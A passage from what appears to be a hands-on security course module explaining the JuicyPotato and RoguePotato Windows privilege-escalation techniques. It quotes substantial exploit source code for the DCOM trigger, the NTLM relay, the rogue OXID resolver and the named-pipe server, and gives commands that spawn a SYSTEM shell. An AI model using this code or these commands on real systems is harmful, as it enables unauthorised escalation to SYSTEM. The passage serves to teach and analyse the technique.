Next, `TriggerDCOM` invokes [`CoGetInstanceFromIStorage`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L213) to create a new privileged COM object and initialize it using the crafted storage object. This causes the privileged COM server to unmarshal the malicious `OBJREF` within its own security context and issue an OXID resolution request to retrieve RPC binding information for the storage object. The local object resolver processes this request and uses the string binding embedded in the `OBJREF` to connect to the attacker-controlled OXID Resolver endpoint, authenticating with privileged credentials.

```cpp
int PotatoAPI::triggerDCOM(void)
{
// <SNIP>

	CLSID clsid;
	CLSIDFromString(olestr, &clsid);
	CLSID tmp;
	//IUnknown IID
	CLSIDFromString(OLESTR("{00000000-0000-0000-C000-000000000046}"), &tmp);
	MULTI_QI qis[1];
	qis[0].pIID = &tmp;
	qis[0].pItf = NULL;
	qis[0].hr = 0;

	//Call CoGetInstanceFromIStorage
	HRESULT status = CoGetInstanceFromIStorage(NULL, &clsid, NULL, CLSCTX_LOCAL_SERVER, t, 1, qis);

// <SNIP>
```



The root cause of this vulnerability, which was later patched, was the direct concatenation of the `OBJREF` string binding into the RPC binding string. Under normal conditions, an RPC binding string follows the format `ncacn_ip_tcp:ADDRESS`. In this format, `ncacn_ip_tcp` specifies the RPC over TCP protocol sequence, `ADDRESS` corresponds to the target address extracted from the `OBJREF` string binding, and `[135]` is the well-known TCP port for the OXID Resolver that is implicitly appended by RPCSS. A crafted `OBJREF` could embed a custom port within the `ADDRESS` field, resulting in `ncacn_ip_tcp:ADDRESS[135]`.

In this scenario, the RPC runtime selects the first port specified in the binding string and ignores the second one, effectively resolving to `ncacn_ip_tcp:ADDRESS`.

The `startCOMListenerThread` method creates a new thread using `CreateThread` to execute `staticStartCOMListener`, which in turn calls `startCOMListener`, as implemented in [this portion of the source code](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L125). Similarly, `startRPCConnetionThread` spawns a thread executing `staticStartRPCConnection`, which invokes `startRPCConnection`.

```cpp
DWORD PotatoAPI::startCOMListenerThread() {
	DWORD ThreadID;
	HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)staticStartCOMListener, (void*)this, 0, &ThreadID);

	return ThreadID;
}

DWORD WINAPI PotatoAPI::staticStartRPCConnection(void* Param) {
	PotatoAPI* This = (PotatoAPI*)Param;
	return This->startRPCConnection();
}

DWORD WINAPI PotatoAPI::staticStartCOMListener(void* Param) {
	PotatoAPI* This = (PotatoAPI*)Param;
	return This->startCOMListener();
}

// <SNIP>
```

At line 250, the `startRPCConnection` function initializes Winsock, creates a socket, and establishes a connection to RPCSS at `127.0.0.1:135`, as shown in [the RPC initialization logic](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L235).

```cpp
// <SNIP>

	if (rpcserver != NULL) {
		memset(myhost, 0, 24);
		wcstombs(myhost, rpcserver, 24);
	}
	else {
		strcpy(myhost, "127.0.0.1");
	}

	if (rpcport != NULL) {
		memset(myport, 0, 12);
		wcstombs(myport, rpcport, 12);
	}
	else {
		strcpy(myport, "135");
	}

	iResult = getaddrinfo(myhost, myport, &hints, &result);
	if (iResult != 0) {
		printf("getaddrinfo failed with error: %d\n", iResult);
		WSACleanup();
		return 1;
	}

	// Attempt to connect to an address
	for (ptr = result; ptr != NULL; ptr = ptr->ai_next) {
		// Create a SOCKET for connecting to server
		ConnectSocket = socket(ptr->ai_family, ptr->ai_socktype, ptr->ai_protocol);
		if (ConnectSocket == INVALID_SOCKET) {
			printf("socket failed with error: %ld\n", WSAGetLastError());
			WSACleanup();
			return 1;
		}

		// Connect to server
		iResult = connect(ConnectSocket, ptr->ai_addr, (int)ptr->ai_addrlen);
		if (iResult == SOCKET_ERROR) {
			closesocket(ConnectSocket);
			ConnectSocket = INVALID_SOCKET;
			continue;
		}

// <SNIP>
```

Once connected, `startRPCConnection` monitors **rpcSendQ** and forwards queued data to RPCSS using the send loop implemented in [this code path](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L316).

```cpp
// <SNIp>

	do {
		//Monitor our sendQ until we have some data to send
		int *len = (int*)rpcSendQ->wait_pop();
		
		fflush(stdout);
		sendbuf = rpcSendQ->wait_pop();

		//Check if we should be opening a new socket before we send the data
		if (newConnection == 1) {
			ConnectSocket = socket(ptr->ai_family, ptr->ai_socktype, ptr->ai_protocol);
			int y = connect(ConnectSocket, ptr->ai_addr, (int)ptr->ai_addrlen);
			newConnection = 0;
		}

		iResult = send(ConnectSocket, sendbuf, *len, 0);
		if (iResult == SOCKET_ERROR) {
			printf("RPC -> send failed with error: %d\n", WSAGetLastError());
			closesocket(ConnectSocket);
			WSACleanup();
			return 0;
		}

// <SNIP>
```

Responses received from RPCSS are placed into the `comSendQ` queue using the corresponding queue handler shown in [the following section of the code](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L327).

```cpp
// <SNIP>

	iResult = recv(ConnectSocket, recvbuf, recvbuflen, 0);
		if (iResult > 0) {
			comSendQ->push((char*)&iResult);
			comSendQ->push(recvbuf);
		}
		else if (iResult == 0) {
			printf("RPC-> Connection closed\n");
		}
		else {
			printf("RPC -> recv failed with error: %d\n", WSAGetLastError());
			return 0;
		}

// <SNIP>
```



In parallel, at line 386, `startCOMListener` initializes Winsock, creates a socket, and configures a TCP listener on the chosen port, as implemented in [the COM listener setup logic](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L411).

```cpp
// <SNIP>

	// Create a SOCKET for connecting to server
	ListenSocket = socket(result->ai_family, result->ai_socktype, result->ai_protocol);
	int optval = 1;
	setsockopt(ListenSocket, SOL_SOCKET, SO_REUSEADDR, (char *)&optval, sizeof(optval));

	if (ListenSocket == INVALID_SOCKET) {
		printf("socket failed with error: %ld\n", WSAGetLastError());
		freeaddrinfo(result);
		WSACleanup();
		return 1;
	}

	// Setup the TCP listening socket
	iResult = bind(ListenSocket, result->ai_addr, (int)result->ai_addrlen);
	//printf("startCOMListener bindresult%d\n", iResult);
	if (iResult == SOCKET_ERROR) {
		printf("bind failed with error: %d\n", WSAGetLastError());
		freeaddrinfo(result);
		closesocket(ListenSocket);
		WSACleanup();
		return 1;
	}

	freeaddrinfo(result);

	iResult = listen(ListenSocket, SOMAXCONN);
	if (iResult == SOCKET_ERROR) {
		printf("listen failed with error: %d\n", WSAGetLastError());
		closesocket(ListenSocket);
		WSACleanup();
		return 1;
	}

// <SNIP>
```



The `startCOMListener` function then enters a loop to handle incoming connections and process received data using `processNtlmBytes`, as shown in [the listener loop implementation](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L411):

```cpp
// <SNIP>

	do {
		iResult = recv(ClientSocket, recvbuf, recvbuflen, 0);
		if (iResult > 0) {
			
			if (!TEST_mode)
				printf(".", iResult);
			
			//check to see if the received packet has NTLM auth information
			processNtlmBytes(recvbuf, iResult);

			//Send all incoming packets to the WinRPC sockets "send queue" and wait for the WinRPC socket to put a packet into our "send queue"
			//put packet in winrpc_sendq
			rpcSendQ->push((char*)&iResult);
			rpcSendQ->push(recvbuf);

			//block and wait for a new item in our sendq
			int* len = (int*)comSendQ->wait_pop();
			sendbuf = comSendQ->wait_pop();

			//Check to see if this is a packet containing NTLM authentication information before sending
			processNtlmBytes(sendbuf, *len);

			//send the new packet sendbuf
			iSendResult = send(ClientSocket, sendbuf, *len, 0);

// <SNIP>
```



The `processNtlmBytes` (line 128 of `JuicyPotato.cpp`) routine invokes `findNTLMBytes` to locate NTLM messages by scanning for the `NTLMSSP` signature. This detection logic is implemented in [the following NTLM parsing routine](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L128):

```cpp
int PotatoAPI::findNTLMBytes(char *bytes, int len) {
	//Find the NTLM bytes in a packet and return the index to the start of the NTLMSSP header.
	//The NTLM bytes (for our purposes) are always at the end of the packet, so when we find the header,
	//we can just return the index
	char pattern[7] = { 0x4E, 0x54, 0x4C, 0x4D, 0x53, 0x53, 0x50 };
	int pIdx = 0;
	int i;
	for (i = 0; i < len; i++) {
		if (bytes[i] == pattern[pIdx]) {
			pIdx = pIdx + 1;
			if (pIdx == 7) return (i - 6);
		}
		else {
			pIdx = 0;
		}
	}
	return -1;
}
```



Based on the detected NTLM message type, `processNtlmBytes` (line 147) dispatches the data to the appropriate NTLM handler.

```cpp
int PotatoAPI::processNtlmBytes(char *bytes, int len) {
	int ntlmLoc = findNTLMBytes(bytes, len);
	if (ntlmLoc == -1) return -1;

	int messageType = bytes[ntlmLoc + 8];
	switch (messageType) {
		case 1:
			//NTLM type 1 message
			negotiator->handleType1(bytes + ntlmLoc, len - ntlmLoc);
			break;
		case 2:
			//NTLM type 2 message
			negotiator->handleType2(bytes + ntlmLoc, len - ntlmLoc);
			break;
		case 3:
			//NTLM type 3 message
			negotiator->handleType3(bytes + ntlmLoc, len - ntlmLoc);
			break;
		default:
			printf("Error - Unknown NTLM message type...");
			return -1;
			break;
	}
	return 0;
}
```



Processed NTLM messages are forwarded to the RPC queue managed by `startRPCConnection`, as shown in [the enqueue logic](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L451). Responses from RPCSS are processed again by `processNtlmBytes` and sent back to the client using [the reply handler](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L461).

```cpp
// <SNIP>

			//check to see if the received packet has NTLM auth information
			processNtlmBytes(recvbuf, iResult);

			//Send all incoming packets to the WinRPC sockets "send queue" and wait for the WinRPC socket to put a packet into our "send queue"
			//put packet in winrpc_sendq
			rpcSendQ->push((char*)&iResult);
			rpcSendQ->push(recvbuf);

			//block and wait for a new item in our sendq
			int* len = (int*)comSendQ->wait_pop();
			sendbuf = comSendQ->wait_pop();

			//Check to see if this is a packet containing NTLM authentication information before sending
			processNtlmBytes(sendbuf, *len);

			//send the new packet sendbuf
			iSendResult = send(ClientSocket, sendbuf, *len, 0);

// <SNIP>
```



To sum up, `startRPCConnection` and `startCOMListener` cooperate to relay NTLM authentication messages between the COM listener and RPCSS:

1. `TriggerDCOM` invokes `CoGetInstanceFromIStorage` to create a privileged BITS COM server and initialize it with a storage object that implements custom marshaling to generate an `OBJREF` pointing to a controlled OXID Resolver endpoint at `127.0.0.1:4444`.
2. The Service Control Manager activates the COM server by requesting object creation through the class factory.
3. The privileged COM server unmarshals the `OBJREF`, extracts the string binding, and issues an OXID resolution request.
4. RPCSS connects to the specified OXID Resolver endpoint and performs `ResolveOxid` using the server's NTLM credentials.
5. The COM listener detects an NTLM Type 1 message and relays it to RPCSS, while `LocalNegotiator::handleType1` performs local impersonation negotiation using `AcquireCredentialsHandle` and `AcceptSecurityContext`, as implemented in [the Type 1 handler](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/LocalNegotiator.cpp#L21).
6. RPCSS responds with an NTLM Type 2 message.
7. The local `AcceptSecurityContext` call also produces an NTLM Type 2 message.
8. Before forwarding the RPCSS NTLM Type 2 message back to the resolver, the NTLM challenge is replaced with the one generated by `AcceptSecurityContext`, as shown in [the replacement logic](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/LocalNegotiator.cpp#L69).
9. The resolver responds with an NTLM Type 3 message.
10. The COM listener calls `LocalNegotiator::handleType3` to complete the authentication exchange, as implemented in [the Type 3 handler](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/LocalNegotiator.cpp#L90).
11. `QuerySecurityContextToken` retrieves the `NT AUTHORITY\SYSTEM` access token, as used in [the final impersonation step](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L676).


![Diagram of Juicy Potato (port 4444) triggering COM activation: CoGetInstanceFromIStorage → SCM → activate BITS COM Server, resolve IStorage OXID via Object Resolver/IOXIDResolver (RPCSS 135), then relay NTLM negotiate/challenge/auth to AcceptSecurityContext, resulting in SYSTEM impersonation.](images/module-334-078.png)<br>

---
## Observe practically how JuicyPotato operates on Windows versions up to Windows 10 1809:

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">JuicyPotato is one of the earliest Potato techniques used to abuse service account tokens for privilege escalation. This technique was <code>patched</code> starting with <code>Windows 10 version 1809 (build 17763)</code> and <code>Windows Server 2019</code>. The Windows version used in the provided lab is <code>Windows Server 2022</code>, which is not vulnerable to this technique. As a result, the following is only reproducible on Windows versions earlier than 1809.</p>
    </div>
</div>

To observe the NTLM relay in practice, execute JuicyPotato under a debugger and capture loopback traffic with Wireshark. First, spawn a shell running as Local Service:

```shell
C:\> .\PsExec64.exe -i -u "nt authority\local service" cmd․exe
```

Then run `JuicyPotato.exe` under WinDbg or [x64dbg](https://x64dbg.com/):

```shell
C:\> JuicyPotato.exe -l 4444 -t * -c {42CBFAA7-A4A7-47BB-B422-BD10E9D02700} -p C:\Windows\System32\cmd․exe
```

Shortly afterward, an `NTLMSSP_NEGOTIATE` message destined for port 4444 becomes visible on Wireshark:

![Wireshark capture on loopback (127.0.0.1) showing a DCE/RPC Bind from port 55251 → 4444 to IOXIDResolver with NTLMSSP_NEGOTIATE authentication; packet details and hex/ASCII payload are displayed.](images/module-334-081.png)<br>

After setting a breakpoint on **`AcceptSecurityContext`** and resuming execution, the debugger should break on this function.

![x64dbg debugging JuicyPotato.exe (PID 5160) in sspicli.dll, stopped at AcceptSecurityContext; register/stack view shows r12 contains “NTLMSSP”.](images/module-334-080.png)<br>

Inspect the input buffer pointer, which is the third argument passed in `r8`, located at `0x2043DCA3070`.

![x64dbg “Dump” memory view showing addresses around 000002043DCA3070, with a highlighted hex byte sequence (starting 90 30 CA 3D 04 02 00 00 …) and the corresponding ASCII text column on the right.](images/module-334-079.png)<br>

The input parameter is a `SecBufferDesc` structure whose third member points to a `SecBuffer` located at `0x2043DCA3090`.

```c
typedef struct _SecBufferDesc {
  unsigned long ulVersion;
  unsigned long cBuffers;
  PSecBuffer    pBuffers;
} SecBufferDesc, *PSecBufferDesc;
```

The `SecBuffer` structure contains the buffer size, type, and a pointer to the data buffer stored at `*pvBuffer`, currently located at `0x3217FFEB80`.

![x64dbg memory dump (“Dump 1”) at address range 000002043DCA3090, with a highlighted byte sequence 80 EB FF 17 32 00 00 00 … shown alongside the ASCII view.](images/module-334-089.png)<br>

The NTLMSSP payload of the Negotiate message can be observed directly in Wireshark.

![x64dbg memory dump showing an NTLMSSP message in memory (ASCII “NTLMSSP” visible), with the byte sequence for the token highlighted.](images/module-334-088.png)<br>

After the `AcceptSecurityContext` call, the NTLM Challenge message resides in a `SecBufferDesc` structure located at `rsp+30`.

![x64dbg “Dump” memory view showing an NTLMSSP authentication token in process memory; the highlighted hex bytes correspond to ASCII strings including “NTLMSSP” and “CORP”.](images/module-334-087.png)<br>

Wireshark displays two `NTLMSSP_CHALLENGE` messages, one originating from RPCSS at `127.0.0.1:135`, and another sent from the COM listener to the resolver using the locally generated challenge.

![Wireshark on loopback (127.0.0.1) showing a DCE/RPC bind_ack (call_id 6) with NTLMSSP_CHALLENGE authentication; packet details display the NTLM challenge for target CORP and the highlighted hex/ASCII “NTLMSSP” blob between ports 135 and 4444/55251.](images/module-334-086.png)<br> ![Wireshark on loopback (127.0.0.1) showing a DCE/RPC bind_ack (call_id 6) between ports 135 and 4444/55251 that includes an NTLMSSP_CHALLENGE for target CORP, with the NTLMSSP blob highlighted in the hex/ASCII pane.](images/module-334-085.png)<br>

The resolver replies with an `NTLMSSP_AUTH` message.

![Wireshark loopback capture showing a DCE/RPC AUTH3 packet (call_id 6) carrying NTLMSSP_AUTH (message type 3); NTLM fields show domain/user/host NULL/empty, with the NTLMSSP blob highlighted in the hex/ASCII pane.](images/module-334-084.png)<br>

The NTLM portion of this response is passed to the final `AcceptSecurityContext` invocation, where it is provided as a `SecBuffer` argument in `r8` to establish a `SYSTEM` security context.

![x64dbg memory dump showing an in‑memory NTLMSSP_AUTH message (ASCII “NTLMSSP” visible), with the authentication token bytes highlighted in hex.](images/module-334-083.png)<br>

Upon completion, JuicyPotato outputs an impersonation token corresponding to `NT AUTHORITY\SYSTEM`.

![Process Hacker showing JuicyPotato.exe (PID 5688) Properties → Handles; the handle list includes a highlighted Token handle for NT AUTHORITY\SYSTEM (impersonation token), alongside other registry/section/thread handles.](images/module-334-082.png)<br>


# RoguePotato
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Navigate to the bottom of this section and click on <code>Click here to spawn the target system!</code>. Then establish an RDP session to the Target IP using the provided credentials. Most of the actions and commands covered from this point to the end of this section can be reproduced directly on the target system, providing a clearer and more practical explanation of the discussed concepts.</p>
    </div>
</div>

<u>Within the test virtual machine, the compiled sample binary and associated tools are located at the following paths:</u>

* **RoguePotato.exe**: `C:\Users\Public\Executables\RoguePotato.exe`
* **PsExec64.exe**: `C:\Users\Public\PSTools\PsExec64.exe`
* **roguepotato_eth.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\roguepotato_eth.pcapng`
* **roguepotato_localhost.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\roguepotato_localhost.pcapng`

---

Because redirecting the OXID Resolver RPC connection locally to an arbitrary TCP port was not intended behavior, Microsoft eventually fixed this issue in Windows 10 version 1809 and Windows Server 2019 by using the `RpcStringBindingCompose` API, which properly escapes additional port information and ignores it during RPC binding creation. Despite this fix, it remains possible to abuse custom storage object marshaling to generate an `OBJREF` that specifies an external OXID Resolver address under attacker control. To retrieve the RPC endpoint for the object exporter, the client must invoke the `IObjectExporter::ResolveOxid` or `IObjectExporter::ResolveOxid2` RPC methods.

```text
[idempotent] error_status_t ResolveOxid2(
   [in] handle_t hRpc,
   [in] OXID* pOxid,
   [in] unsigned short cRequestedProtseqs,
   [in, ref, size_is(cRequestedProtseqs)]
     unsigned short arRequestedProtseqs[],
   [out, ref] DUALSTRINGARRAY** ppdsaOxidBindings,
   [out, ref] IPID* pipidRemUnknown,
   [out, ref] DWORD* pAuthnHint,
   [out, ref] COMVERSION* pComVersion
 );
```

With a rogue OXID Resolver, it is possible to implement a custom `ResolveOxid2` server routine that returns a binding string pointing to an RPC endpoint under attacker control. This forces the caller to connect to an attacker-controlled RPC listener, where impersonation can be performed using `RpcImpersonateClient`. However, this approach initially results in an identification token, which cannot directly be used to impersonate the client security context.

![Diagram of COM activation and OXID resolution: COM Client calls CoGetInstanceFromIStorage to SCM, which activates BITS COM Server; Object Resolver/IOXIDResolver (RPCSS 135) resolves the IStorage OXID via a rogue OXID resolver on TCP/135 and performs RPC binding to ncacn_ip_tcp:localhost, after which the BITS server connects to an RPC listener on port 4444.](images/module-334-091.png)<br>

Because the attacker fully controls the OXID Resolver response, it is also possible to return a binding string that uses a Connection-Oriented RPC transport over SMB, using `ncacn_np`, instead of the default TCP transport `ncacn_ip_tcp`. The combination of a COM activation trigger and an RPC endpoint exposed over SMB forms the basis of the exploitation technique known as RoguePotato.

![Diagram of COM activation/OXID resolution: COM Client calls CoGetInstanceFromIStorage to SCM, which activates BITS COM Server; Object Resolver/IOXIDResolver (RPCSS 135) resolves the IStorage OXID via a rogue OXID resolver (TCP/135), then connects to ncacn_np:localhost/pipe/epmapper (RPC over SMB endpoint mapper).](images/module-334-090.png)<br>

Consider the following RoguePotato implementation, where the primary logic resides in the [`RoguePotato`](https://github.com/antonioCoco/RoguePotato/blob/master/RoguePotato/RoguePotato.cpp#L99) function. Execution begins by enabling the `SE_IMPERSONATE_NAME` privilege and invoking `SetWinDesktopPerms`.

```cpp
void RoguePotato(wchar_t *commandline, wchar_t *pipe_placeholder, wchar_t *listening_port) {
	DWORD threadId;
	wchar_t pipename[MAX_PATH];
	if (!EnablePriv(NULL, SE_IMPERSONATE_NAME))
	{
		wprintf(L"[-] A privilege is missing: '%ws'. Exiting ...\n", SE_IMPERSONATE_NAME);
		exit(-1);
	}
	
	SetWinDesktopPerms();

	if (listening_port != NULL) {
		printf("[*] Creating Rogue OXID resolver thread\n");
		CreateThread(NULL, 0, ThreadOxid, (LPVOID)listening_port, 0, &threadId);
	}
	else
		printf("[!] RogueOxidResolver not run locally. Ensure you run it on your remote machine\n");
	
	if(pipe_placeholder == NULL)
		GenRandomString(gPipeName, 10);
	else
		wcstombs(gPipeName, pipe_placeholder, MAX_PATH-1);
	
	wsprintf(pipename, L"\\\\.\\pipe\\%S\\pipe\\epmapper", gPipeName);
	CreatePipeServer(pipename);	
}
```



The [`SetWinDesktopPerms`](https://github.com/antonioCoco/RoguePotato/blob/master/RoguePotato/RoguePotato.cpp#L218) function adjusts the permissions of the current window station and desktop to allow [`CreateProcessAsUser`](https://learn.microsoft.com/fr-fr/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasusera) execution within Session 0.

```cpp
void SetWinDesktopPerms()
{
	HWINSTA hwinstaold = GetProcessWindowStation();
	DWORD lengthNeeded;
	memset(WinStationName, 0, sizeof(WinStationName));
	GetUserObjectInformationW(hwinstaold, UOI_NAME, WinStationName, 256, &lengthNeeded);

	HWINSTA hwinsta = OpenWindowStationW(WinStationName, FALSE, READ_CONTROL | WRITE_DAC);

	if (!SetProcessWindowStation(hwinsta))
		printf("[-] Error SetProcessWindowStation:%d\n", GetLastError());

	HDESK hdesk = OpenDesktop(
		L"default",
		0,
		FALSE,
		READ_CONTROL | WRITE_DAC |
		DESKTOP_WRITEOBJECTS | DESKTOP_READOBJECTS
	);
	if (hdesk == NULL)
		printf("[-] Error open Desktop:%d\n", GetLastError());
	if (!SetProcessWindowStation(hwinstaold))
		printf("[-] Error SetProcessWindowStation2:%d\n", GetLastError());


	PSID psid = BuildEveryoneSid();
	//printf("psid=%0x\n", psid);
	if (!AddTheAceWindowStation(hwinstaold, psid))
		printf("[-] Error add Ace Station:%d\n", GetLastError());
	if (!AddTheAceDesktop(hdesk, psid))
		printf("[-] Error add Ace desktop:%d\n", GetLastError());
	//free(psid);
	CloseWindowStation(hwinsta);

	CloseDesktop(hdesk);
}
```



If the rogue OXID Resolver is intended to run locally, with the OXID Resolver address pointing to an external redirector that forwards traffic back to the local resolver, RoguePotato starts `ThreadOxid` in a separate thread at line 112 of `RoguePotato.cpp`.

```cpp
  // <SNIP>

  SetWinDesktopPerms();

	if (listening_port != NULL) {
		printf("[*] Creating Rogue OXID resolver thread\n");
		CreateThread(NULL, 0, ThreadOxid, (LPVOID)listening_port, 0, &threadId);
	}
	else
		printf("[!] RogueOxidResolver not run locally. Ensure you run it on your remote machine\n");

  // <SNIP>
```



The `ThreadOxid` routine (line 210) executes `RunRogueOxidResolver`.

```cpp
DWORD WINAPI ThreadOxid(LPVOID lpParam)
{
	char listening_port[6];
	wcstombs(listening_port, (const wchar_t*)lpParam, MAX_PATH - 1);
	RunRogueOxidResolver(listening_port);
	return 0;
}
```



`RunRogueOxidResolver` configures and launches an RPC server listener that implements the `IObjectExporter` interface.

```cpp
int RunRogueOxidResolver(char* listening_port) {
	RPC_STATUS status;
	RPC_BINDING_VECTOR* pbindingVector = 0;
	// Uses the protocol combined with the endpoint for receiving
	// remote procedure calls.
	const char* pszProtocolSequence = "ncacn_ip_tcp";
	const char* pszEndpoint = listening_port;
	unsigned char* pszSecurity = NULL;
	unsigned int cMaxCalls = 20;

	status = RpcServerUseProtseqEpA((RPC_CSTR)pszProtocolSequence, cMaxCalls, (RPC_CSTR)pszEndpoint, pszSecurity);
	if (status) {
		printf("[-] RpcServerUseProtseqEp() failed with status code %d\n", status);
		return (-1);
	}

	status = RpcServerRegisterIf2(
		IObjectExporter_v0_0_s_ifspec, // Interface to register.
		NULL, // Use the MIDL generated entry-point vector.
		NULL, // Use the MIDL generated entry-point vector.
		RPC_IF_ALLOW_CALLBACKS_WITH_NO_AUTH, // Forces use of security callback.
		RPC_C_LISTEN_MAX_CALLS_DEFAULT, // Use default number of concurrent calls.
		(unsigned)-1, // Infinite max size of incoming data blocks.
		SecurityCallback); // Naive security callback
	if (status) {
		printf("[-] RpcServerRegisterIf2() failed with status code %d\n", status);
		return (-1);
	}

	status = RpcServerInqBindings(&pbindingVector);
	if (status) {
		printf("[-] RpcServerInqBindings() failed with status code %d\n", status);
		return (-1);
	}

	status = RpcServerRegisterAuthInfoA((RPC_CSTR)"",
		RPC_C_AUTHN_WINNT,
		NULL,
		NULL);
	if (status) {
		printf("[-] RpcServerRegisterAuthInfoA() failed with status code %d\n", status);
		return (-1);
	}

// <SNIP>
```



The rogue RPC server provides its own [`ResolveOxid2`](https://github.com/antonioCoco/RoguePotato/blob/master/RogueOxidResolver/RogueOxidResolver.cpp#L153) implementation, returning binding information in `ppdsaOxidBindings` that points to a malicious epmapper named pipe. The RPC Endpoint Mapper normally runs on TCP port 135 but is also accessible via `\\pipe\\epmapper`. RoguePotato uses a specially crafted epmapper pipe path, originally derived from PrintSpoofer, instead of the default pipe controlled by `SYSTEM`.

```cpp
error_status_t ResolveOxid2
(
	handle_t        hRpc,
	OXID* pOxid,
	unsigned short  cRequestedProtseqs,
	unsigned short  arRequestedProtseqs[],
	DUALSTRINGARRAY** ppdsaOxidBindings,
	IPID* pipidRemUnknown,
	DWORD* pAuthnHint,
	COMVERSION* pComVersion
)
{
	printf("[*] ResolveOxid2 RPC call, this is for us!\n");

	*pAuthnHint = 0x2;
	CLSIDFromString(OLESTR("{99fcfec4-5260-101b-bbcb-00aa0021347a}"), (CLSID*)pipidRemUnknown);

	char endpoint[MAX_PATH];

	sprintf_s(endpoint, MAX_PATH, "localhost/pipe/%s[\\pipe\\epmapper]", gPipeName);
	//sprintf_s(endpoint, MAX_PATH, "127.0.0.1[\\pipe\\%s\\pipe\\epmapper]", gPipeName);

	int endpoint_len = (int)strlen(endpoint) + 1;
	char principalName[] = "NT AUTHORITY\\NETWORK SERVICE";
	int nEntries = (1 + endpoint_len + 1 + 2 + sizeof(principalName) + 1);
	int securityOffset = (1 + endpoint_len) + 1;
	COMVERSION outputCom;
	outputCom.MajorVersion = 5;
	outputCom.MinorVersion = 7;
	*pComVersion = outputCom;
	*ppdsaOxidBindings = (DUALSTRINGARRAY*)malloc(nEntries * sizeof(WCHAR) + sizeof(DUALSTRINGARRAY));
	(*ppdsaOxidBindings)->wNumEntries = nEntries;
	(*ppdsaOxidBindings)->wSecurityOffset = securityOffset;
	(*ppdsaOxidBindings)->aStringArray[0] = 0x0F; //ncacn_np
	//(*ppdsaOxidBindings)->aStringArray[0] = 0x07; //ncacn_ip_tcp

// <SNIP>
```



RoguePotato then either uses a provided named pipe name or generates a random one and calls `CreatePipeServer` at line 123 of `RoguePotato.cpp`:

```cpp
// <SNIP>

	if(pipe_placeholder == NULL)
		GenRandomString(gPipeName, 10);
	else
		wcstombs(gPipeName, pipe_placeholder, MAX_PATH-1);
	
	wsprintf(pipename, L"\\\\.\\pipe\\%S\\pipe\\epmapper", gPipeName);
	CreatePipeServer(pipename);	
}
```



The [`CreatePipeServer`](https://github.com/antonioCoco/RoguePotato/blob/master/RoguePotato/PipeServer.cpp#L94) function launches the named pipe server thread `PipeServer` and the DCOM trigger thread `ThreadTriggerDCOM`.

```cpp
int CreatePipeServer(wchar_t* pipename)
{
	HANDLE hThread1 = NULL;
	DWORD dwThreadId1 = 0;
	
	printf("[*] Creating Pipe Server thread..\n");
	hThread1 = CreateThread(NULL, 0, PipeServer, pipename, 0, &dwThreadId1);
	printf("[*] Creating TriggerDCOM thread...\n");
	CreateThread(NULL, 0, ThreadTriggerDCOM, NULL, 0, &dwThreadId1);
	DWORD dwWait = WaitForSingleObject(hThread1, THREAD_TIMEOUT);

	if (dwWait != WAIT_OBJECT_0)
	{
		wprintf(L"[-] Named pipe didn't received any connect request. Exiting ... \n");
		exit(-1);
	}

	return 1;
}
```



`ThreadTriggerDCOM` invokes [`TriggerDCOM`](https://github.com/antonioCoco/RoguePotato/blob/master/RoguePotato/RoguePotato.cpp#L156), which unmarshals the crafted `OBJREF` and initiates the OXID resolution sequence in the same manner as JuicyPotato.

```cpp
void TriggerDCOM()
{
	CoInitialize(NULL);

	//Create IStorage object
	IStorage* stg = NULL;
	ILockBytes* lb = NULL;
	HRESULT res;

	res = CreateILockBytesOnHGlobal(NULL, TRUE, &lb);
	res = StgCreateDocfileOnILockBytes(lb, STGM_CREATE | STGM_READWRITE | STGM_SHARE_EXCLUSIVE, 0, &stg);

	//Initialze IStorageTrigger object
	IStorageTrigger* t = new IStorageTrigger(stg);

	CLSID clsid;
	CLSIDFromString(clsid_string, &clsid);
	CLSID tmp;
	//IUnknown IID
	CLSIDFromString(OLESTR("{00000000-0000-0000-C000-000000000046}"), &tmp);
	MULTI_QI qis[1];
	qis[0].pIID = &tmp;
	qis[0].pItf = NULL;
	qis[0].hr = 0;

	//Call CoGetInstanceFromIStorage
	printf("[*] Calling CoGetInstanceFromIStorage with CLSID:%S\n", clsid_string);
	HRESULT status = CoGetInstanceFromIStorage(NULL, &clsid, NULL, CLSCTX_LOCAL_SERVER, t, 1, qis);

	if (status == CO_E_BAD_PATH) {
		printf("[!] Error. CLSID %S not found. Bad path to object.\n", clsid_string);
		exit(-1);
	}
	//debug
	//printf("[*] CoGetInstanceFromIStorage status:0x%x\n", status);
	CoUninitialize();
}
```

